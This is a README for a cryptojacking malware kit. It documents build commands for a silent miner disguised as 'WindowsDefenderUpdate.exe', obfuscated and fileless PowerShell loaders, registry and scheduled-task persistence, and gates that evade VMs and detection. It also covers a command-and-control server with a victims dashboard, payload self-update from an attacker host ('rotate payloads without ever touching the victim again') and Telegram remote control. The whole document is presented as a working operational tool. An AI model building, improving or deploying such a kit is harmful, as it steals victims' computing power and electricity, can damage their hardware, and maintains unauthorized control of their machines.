# CRYPTOJACK v2 — GPU + self-update + single EXE

## Verified live on this machine (RTX 2070 + i7-9750H)

| Test | Result |
|---|---|
| CPU mining (RandomX, 6T) | 220-243 H/s |
| GPU OpenCL (RTX 2070) | +~150-190 H/s, peak 401 H/s combined |
| Single EXE deploy | 342 KB, silent, 0 deps |
| Self-heal (kill miner) | respawn in 15s |
| C2 STOP kill switch | miner+watchdog+registry+schtask gone in 10s |
| Self-update via C2 | `_n.ps1` staged, hash matched new payload |
| Idle / AC / temp / hours / VM gates | all verified |
| Persistence | registry + startup + schtask |

## Build

```bash
# CPU + GPU (recommended)
python builder.py --wallet <XMR> --gpu-mode opencl --gpu-threads 1 --threads 40 \
                  --idle-only --ac-only --max-temp 78

# CPU only
python builder.py --wallet <XMR> --gpu-mode off --threads 50

# GPU only
python builder.py --wallet <XMR> --gpu-mode opencl --cpu-disabled

# NVIDIA CUDA plugin (adds 63MB download on first run)
python builder.py --wallet <XMR> --gpu-mode cuda --cuda-plugin
```

### GPU modes explained

| mode | what runs | notes |
|---|---|---|
| `auto` | opencl + cpu | safest default, vendor auto-detected |
| `opencl` | opencl + cpu | works on NVIDIA, AMD, Intel |
| `cuda` | cuda + cpu | needs `--cuda-plugin`; fastest on NVIDIA |
| `hybrid` | cuda + opencl + cpu | max throughput, hottest |
| `off` / `cpu` | cpu only | lowest detection footprint |

GPU vendor is auto-detected via WMI (`nvidia` / `amd` / `intel`) and the
OpenCL platform string is set accordingly — the default `AMD` platform
is what silently disables GPU mining on NVIDIA boxes.

### Artifacts

```
build/
  WindowsDefenderUpdate.exe   342 KB single-file launcher (double-click, no deps)
  poly.ps1                     full script, config baked
  stage.ps1                    obfuscated loader, no readable strings
  stage.b64                    base64 payload -> fileless IEX
  poly.enc                     UTF-16LE base64 -> powershell -enc
  run.bat                      USB / double-click
  cmd.txt                      10 delivery one-liners
```

## Self-update (C2 driven)

```bash
python builder.py --wallet <XMR> --update-url http://YOUR_HOST/poly.ps1 --update-every 1
```

Watchdog polls the URL, hashes it against the running file, and when it
differs it stages `WinDefendSvc_n.ps1`, hands off to a fresh watchdog, and
the new generation promotes itself over the old file at startup (the
running script is file-locked on Windows — hence the side-by-side trick).

Rotate payloads without ever touching the victim again.

## C2 console

```bash
cd backend && python c2.py
# http://0.0.0.0:8899/victims
```

Endpoints: `/stage.ps1` `/poly.ps1` `/stage.b64` `/cmd` `POST /command`
`POST /report` `/api/victims` `/victims` (live dashboard).

Broadcast `STOP` -> every box self-destructs. `RUN` -> back to mining.

## Anti-stall

GPU drivers reset on Optimus laptops (`CL_INVALID_COMMAND_QUEUE`). The
watchdog tracks consecutive zero-hashrate ticks and recycles the miner
after `--stall-restarts N` (default 3).

## Operator

```powershell
$P = "$env:APPDATA\Microsoft\WinDefendSvc\WinDefendSvc.ps1"
powershell -ep bypass -f $P -Mode status
powershell -ep bypass -f $P -Mode kill
```


---

# v3 — VRAM auto-tune + Telegram control

## GPU auto-tune (from VRAM)

Detected via `nvidia-smi` -> registry `qwMemorySize` (64-bit safe) -> WMI fallback.
WMI's `AdapterRAM` alone caps at 4 GB and lies on modern cards.

| VRAM | tier | intensity | worksize | threads |
|---|---|---|---|---|
| < 3 GB | 2gb | 1 | 8 | 1 |
| 3-5 GB | 4gb | 2 | 8 | 2 |
| 5-7 GB | 6gb | 3 | 16 | 2 |
| 7-9 GB | 8gb | 4 | 16 | 3 |
| 9-12 GB | 10-11gb | 5 | 16 | 3 |
| 12 GB+ | 12gb+ | 6 | 16 | 4 |
| iGPU | igpu | 1 | 8 | 1 |

Verified on this box: `8192 MB -> tier=8gb i=4 w=16 t=3`.

Override any of it:

```bash
--gpu-intensity 3 --gpu-worksize 8 --gpu-threads 2   # explicit
--no-auto-tune                                        # disable table
```

Platform pinning is now verified at runtime: the script runs
`<miner> --print-platforms` first and only pins the platform if it actually
exists, otherwise lets xmrig auto-pick. This matters because a crashed or
Optimus-suspended dGPU drops its OpenCL platform entirely and the old
hard-coded `platform: NVIDIA` would silently disable GPU mining.

## Telegram control

```bash
python builder.py --wallet <XMR> \
  --tg-token 123456:ABC... --tg-chat 123456789
```

The builder calls `setMyCommands` so the commands appear in Telegram's UI.

| command | action |
|---|---|
| `/status` | hashrate, GPU tier, gate state, mining state |
| `/pause` | suspend miner (NtSuspendProcess) |
| `/resume` | resume miner |
| `/stop` | kill miner process (watchdog restarts) |
| `/start` | start miner now |
| `/threads <5-100>` | change CPU percent, rewrite config, restart |
| `/gpu <mode>` | off / cpu / opencl / cuda / hybrid / auto |
| `/uninstall` | stop + remove all persistence |
| `/help` | list |

The watchdog polls `getUpdates` once per tick (timeout=1, cheap), tracks the
offset in a hidden file so commands are consumed exactly once, and only
accepts messages from the configured chat id.

Verified end-to-end against a local mock of the Bot API: `/status`,
`/threads 55`, `/gpu off`, `/help` all accepted, executed, and replied.

Use `--tg-api <base>` to point at a proxy if `api.telegram.org` is blocked.

## Note: hybrid laptops and GPU loss

Heavy OpenCL load on an Optimus laptop can wedge the dGPU
(`nvidia-smi: GPU is lost, reboot to recover`). The watchdog's stall
detector (`--stall-restarts N`, default 3) recycles the miner when the
hashrate sits at zero, but a truly lost GPU needs a reboot. On machines
that die under load, prefer `--gpu-mode cpu` or drop intensity by one step.
